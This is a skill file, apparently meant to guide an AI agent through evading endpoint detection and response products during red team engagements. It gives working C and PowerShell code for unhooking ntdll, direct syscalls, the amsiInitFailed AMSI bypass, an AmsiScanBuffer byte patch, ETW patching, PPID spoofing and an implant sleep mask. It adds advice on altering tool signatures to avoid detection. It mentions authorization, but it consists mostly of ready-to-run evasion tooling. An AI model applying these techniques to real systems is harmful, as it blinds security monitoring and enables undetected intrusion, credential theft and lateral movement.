---
name: offensive-edr-evasion
description: 'Bypasses endpoint detection and response (EDR) products during authorized red
  team engagements. Covers the four primary evasion surfaces: userland API hook removal
  (unhooking ntdll.dll by mapping a clean copy from disk or KnownDlls), direct and indirect
  syscalls (SysWhispers3, HellsGate, HalosGate) to skip hooked stubs entirely, AMSI
  neutralization (AmsiScanBuffer patching, amsiInitFailed toggle, CLR hooking), and ETW
  telemetry blinding (EtwEventWrite patching, provider unregistration). Extends into
  behavioral evasion: PPID spoofing via PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, process
  injection variants (APC queue, thread hijack, module stomping, ThreadlessInject), sleep-mask
  memory encryption to defeat periodic memory scans, and DLL side-loading through signed
  Microsoft binaries. Includes the honesty gate: bypassing one layer does not equal full
  evasion -- EDR products stack kernel callbacks, ETW-Ti, minifilters, and behavioral ML;
  confirm each layer independently. Use when an EDR is blocking execution, when preparing
  loaders or implants for a mature-defender environment, or when validating detection
  coverage as a purple team exercise. Activates for EDR bypass, AMSI bypass, ETW patching,
  unhooking, direct syscalls, process injection, sleep mask, PPID spoofing, and AV evasion.

  '
domain: cybersecurity
subdomain: red-teaming
tags:
- EDR
- evasion
- AMSI
- ETW
- syscalls
- unhooking
- process-injection
- PPID-spoofing
- red-teaming
- ATT&CK-T1562.001
- ATT&CK-T1055
- ATT&CK-T1218
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1562.001
- T1055
- T1218
- T1036
- T1027
related_skills:
- offensive-shellcode
- offensive-advanced-redteam
- offensive-persistence
---
# Offensive: EDR / Endpoint Evasion

## When to Use

Use this skill when an endpoint detection and response product is blocking your payload
execution, flagging your process injection, or killing your implant during an authorized
red team engagement. EDR evasion is not a single technique -- it is a layered discipline
that must address every telemetry source the product uses: userland API hooks (ntdll
inline patches), kernel callbacks (PsSetCreateProcessNotifyRoutine, ObRegisterCallbacks),
ETW providers (Microsoft-Windows-Threat-Intelligence), and AMSI for script engines.

Bypassing one layer while ignoring the others gives a false sense of success. A loader
that unhooks ntdll but ignores ETW-Ti will still be caught by kernel-level telemetry.

**Authorization:** EDR evasion techniques modify OS security subsystems. Confirm your
rules of engagement explicitly permit endpoint security bypass, and coordinate with the
client's security team if a "notify on detection" threshold is defined.

## Prerequisites

- A Windows 10/11 target with a commercial EDR (CrowdStrike, SentinelOne, Microsoft
  Defender for Endpoint, Carbon Black, Elastic EDR, etc.).
- A development environment for compiling loaders (Visual Studio, mingw-w64, or Zig).
- SysWhispers3, HellsGate, or HalosGate for syscall stub generation.
- A staging/test environment that mirrors the target EDR version for pre-engagement
  validation (never test evasion live on the first attempt).

## The Evasion Gate (read first -- non-negotiable)

**Bypassing a single detection layer is not full evasion.** EDR products stack multiple
independent telemetry sources. Passing one check means nothing if another catches you.

**NOT evasion proof:**
- AMSI bypassed but ETW-Ti still feeding the kernel driver -- your .NET assembly load is
  still logged at the kernel level.
- ntdll unhooked but the EDR's kernel callback fires on NtCreateThreadEx -- your remote
  thread injection is still caught.
- Sleep mask active but the EDR scans on syscall return, not on timer -- your encrypted
  memory is decrypted at exactly the moment the EDR looks.

**IS confirmed evasion:**
- Payload executes, establishes C2 callback, and no alert fires in the EDR console after
  a 15-minute observation window.
- Process injection succeeds and the target process continues running with no EDR-initiated
  termination or quarantine.
- Post-exploitation commands execute through the implant without triggering behavioral
  detections (credential access, lateral movement).

Test evasion in a lab with the same EDR version before executing on target.

## Workflow

### Step 1 -- Identify the EDR product and its hook surface

```powershell
# List loaded security DLLs in a target process
Get-Process -Name explorer | ForEach-Object {
    $_.Modules | Where-Object { $_.ModuleName -match 'crowd|sentinel|carbon|elastic|defender|cylance|sophos' }
} | Select-Object ModuleName, FileName
```

```bash
# From a Meterpreter/Beacon session, check for EDR drivers
reg query "HKLM\SYSTEM\CurrentControlSet\Services" /s /f "CrowdStrike" 2>nul
sc query csagent
sc query SentinelAgent
wmic service get name,pathname | findstr /i "crowd sentinel carbon elastic defender"
```

### Step 2 -- Unhook ntdll.dll (remove userland API hooks)

Map a clean copy of ntdll.dll from disk and overwrite the hooked `.text` section in
memory. This removes all inline patches the EDR placed on API functions.

```c
// Read clean ntdll from disk (or from KnownDlls)
HANDLE hFile = CreateFileW(L"C:\\Windows\\System32\\ntdll.dll",
    GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
HANDLE hMap = CreateFileMapping(hFile, NULL, PAGE_READONLY, 0, 0, NULL);
LPVOID cleanNtdll = MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0);

// Parse PE headers to find .text section
PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)cleanNtdll;
PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)cleanNtdll + dos->e_lfanew);
PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
    if (!strcmp((char*)sec[i].Name, ".text")) {
        LPVOID hookedBase = (LPVOID)((BYTE*)GetModuleHandleA("ntdll.dll")
            + sec[i].VirtualAddress);
        DWORD oldProtect;
        VirtualProtect(hookedBase, sec[i].Misc.VirtualSize,
            PAGE_EXECUTE_READWRITE, &oldProtect);
        memcpy(hookedBase, (BYTE*)cleanNtdll + sec[i].PointerToRawData,
            sec[i].Misc.VirtualSize);
        VirtualProtect(hookedBase, sec[i].Misc.VirtualSize,
            oldProtect, &oldProtect);
        break;
    }
}
```

### Step 3 -- Direct syscalls (bypass ntdll entirely)

Instead of calling ntdll functions (which the EDR can re-hook), invoke the kernel
syscall instruction directly with the correct SSN (System Service Number).

```c
// SysWhispers3-style stub (x64) -- resolve SSN at runtime via HalosGate
// HalosGate: if the target syscall stub is hooked (starts with JMP not MOV),
// walk neighboring stubs (+/- 1,2,...) that are clean, read their SSN, and
// compute the target SSN by offset.
extern NTSTATUS NtAllocateVirtualMemory(
    HANDLE ProcessHandle, PVOID *BaseAddress, ULONG_PTR ZeroBits,
    PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect);
// The assembly stub does: MOV R10, RCX; MOV EAX, <SSN>; SYSCALL; RET
```

```bash
# Generate syscall stubs with SysWhispers3
git clone https://github.com/klezVirus/SysWhispers3
cd SysWhispers3
python3 syswhispers.py -a x64 -l masm -f NtAllocateVirtualMemory,NtWriteVirtualMemory,NtCreateThreadEx,NtProtectVirtualMemory -o syscalls
```

### Step 4 -- Patch AMSI (neutralize script-engine scanning)

```powershell
# Toggle amsiInitFailed -- prevents AMSI from initializing in this session
$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$f=$a.GetField('amsiInitFailed','NonPublic,Static')
$f.SetValue($null,$true)
```

```c
// Patch AmsiScanBuffer in amsi.dll to return AMSI_RESULT_CLEAN
// Find amsi.dll base, resolve AmsiScanBuffer export, overwrite first
// bytes with: MOV EAX, 0x80070057 (E_INVALIDARG); RET
HMODULE amsi = LoadLibraryA("amsi.dll");
FARPROC addr = GetProcAddress(amsi, "AmsiScanBuffer");
DWORD oldProtect;
VirtualProtect(addr, 6, PAGE_EXECUTE_READWRITE, &oldProtect);
// xB8 57 00 07 80 C3 = mov eax, 0x80070057; ret
memcpy(addr, "\xB8\x57\x00\x07\x80\xC3", 6);
VirtualProtect(addr, 6, oldProtect, &oldProtect);
```

### Step 5 -- Patch ETW (blind telemetry)

```c
// Patch EtwEventWrite in ntdll.dll to return immediately
// This prevents ETW providers from logging your activity
FARPROC etw = GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite");
DWORD old;
VirtualProtect(etw, 1, PAGE_EXECUTE_READWRITE, &old);
*(BYTE*)etw = 0xC3;  // RET
VirtualProtect(etw, 1, old, &old);
```

Note: this does NOT blind kernel-mode ETW-Ti (Microsoft-Windows-Threat-Intelligence).
Kernel callbacks and ETW-Ti require a kernel driver or a vulnerable driver (BYOVD) to
neutralize -- significantly raising the operational bar.

### Step 6 -- PPID spoofing and process attribute manipulation

```c
// Create a process with a spoofed parent PID
STARTUPINFOEXW si = { sizeof(si) };
SIZE_T attrSize;
InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(
    GetProcessHeap(), 0, attrSize);
InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

HANDLE hParent = OpenProcess(PROCESS_ALL_ACCESS, FALSE, parentPid);
UpdateProcThreadAttribute(si.lpAttributeList, 0,
    PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &hParent, sizeof(HANDLE), NULL, NULL);

PROCESS_INFORMATION pi;
CreateProcessW(L"C:\\Windows\\System32\\svchost.exe", NULL, NULL, NULL,
    FALSE, EXTENDED_STARTUPINFO_PRESENT | CREATE_SUSPENDED, NULL, NULL,
    (LPSTARTUPINFOW)&si, &pi);
```

### Step 7 -- Sleep mask (encrypt implant memory between callbacks)

Between C2 check-ins, encrypt the implant's memory region so periodic EDR scans find
only ciphertext. Decrypt on wake, execute, re-encrypt before sleep.

```c
// Pseudocode for sleep-mask cycle
void sleep_mask_loop(PBYTE implant, SIZE_T size, DWORD sleepMs) {
    BYTE key[16];
    generate_random_key(key);
    while (running) {
        xor_encrypt(implant, size, key);
        DWORD old;
        VirtualProtect(implant, size, PAGE_READWRITE, &old);
        Sleep(sleepMs);
        VirtualProtect(implant, size, PAGE_EXECUTE_READ, &old);
        xor_encrypt(implant, size, key);  // decrypt
        execute_beacon_task();
    }
}
```

## Evasion Technique Reference

| Technique | Bypasses | Does NOT bypass | OPSEC risk |
|-----------|----------|-----------------|------------|
| ntdll unhooking | Userland inline hooks | Kernel callbacks, ETW-Ti | Medium -- EDR may detect the remap |
| Direct syscalls | Userland hooks, IAT monitoring | Kernel callbacks, call-stack inspection | Low if SSN resolved dynamically |
| AMSI patch | PowerShell/VBS/.NET scanning | File-based AV, ETW | Low -- per-process only |
| ETW user patch | User-mode ETW providers | Kernel ETW-Ti, minifilters | Medium -- detectable via integrity check |
| PPID spoof | Process tree heuristics | Kernel PsSetCreate callback | Low |
| Sleep mask | Periodic memory scans | Scan-on-syscall-return EDRs | Low |
| DLL side-load | Application whitelisting | Signature verification, hash checks | Medium |

## Validation Gate (before reporting)

1. **What did you actually bypass?** Name the specific EDR product and version. Show
   that your payload executed, called back to C2, and no alert appeared in the EDR
   console after a 15-minute dwell. A lab bypass without naming the product/version
   is not a finding.
2. **What does the target lose?** EDR evasion enables follow-on actions (credential
   access, lateral movement, data exfiltration). Report the evasion as the enabler and
   the follow-on impact as the finding severity driver.
3. **Reproducible in scope?** The exact EDR version, OS build, and patch level are
   documented. Another operator can replicate from these steps on the same target
   configuration.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Inline hook** | EDR overwrites the first bytes of an ntdll function with a JMP to its inspection routine |
| **SSN** | System Service Number -- the index into the kernel's SSDT that identifies each syscall |
| **ETW-Ti** | Threat Intelligence ETW provider running in kernel mode; cannot be patched from userland |
| **AMSI** | Antimalware Scan Interface -- Windows sends script/assembly content to registered AV before execution |
| **Sleep mask** | Encrypting implant memory between C2 callbacks to defeat periodic memory scans |
| **PPID spoofing** | Creating a process with a falsified parent to defeat process-tree heuristics |

## Tools & Systems

- **SysWhispers3** -- generate direct/indirect syscall stubs for MASM/GAS
- **HellsGate / HalosGate** -- runtime SSN resolution by parsing clean ntdll stubs
- **ThreadlessInject** -- process injection without creating new threads
- **Donut** -- convert PE/DLL/.NET assemblies to position-independent shellcode
- **NimPackt / ScareCrow** -- evasive loader frameworks
- **SharpBlock** -- block EDR DLL injection into child processes

## Common Pitfalls

- **Testing only in a lab without the real EDR.** Windows Defender is not CrowdStrike.
  Each product has different hook points, kernel callbacks, and behavioral rules.
- **Unhooking ntdll but ignoring kernel callbacks.** The EDR's kernel driver fires
  PsSetCreateProcessNotifyRoutine independently of any userland hook.
- **Using default tool signatures.** SysWhispers stubs, Donut headers, and Cobalt Strike
  watermarks are all signatured. Modify before use.
- **Patching AMSI globally instead of per-process.** Global patches affect other
  processes and are more likely to trigger integrity alerts.
- **Forgetting call-stack inspection.** Some EDRs validate that the call to
  NtCreateThreadEx originated from a legitimate image-backed address, not shellcode
  in RWX memory. Indirect syscalls or stack spoofing are needed.

## Related Skills & Chains

- **offensive-shellcode** -- EDR-evasive shellcode loaders are the delivery vehicle for
  the techniques described here.
- **offensive-advanced-redteam** -- EDR evasion is one component of a full red team
  engagement's defense evasion phase.
- **offensive-persistence** -- persistence mechanisms must also survive EDR scrutiny;
  combine evasion techniques with persistence methods.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research by MDSec, SpecterOps, and the SysWhispers/HellsGate open-source projects.*
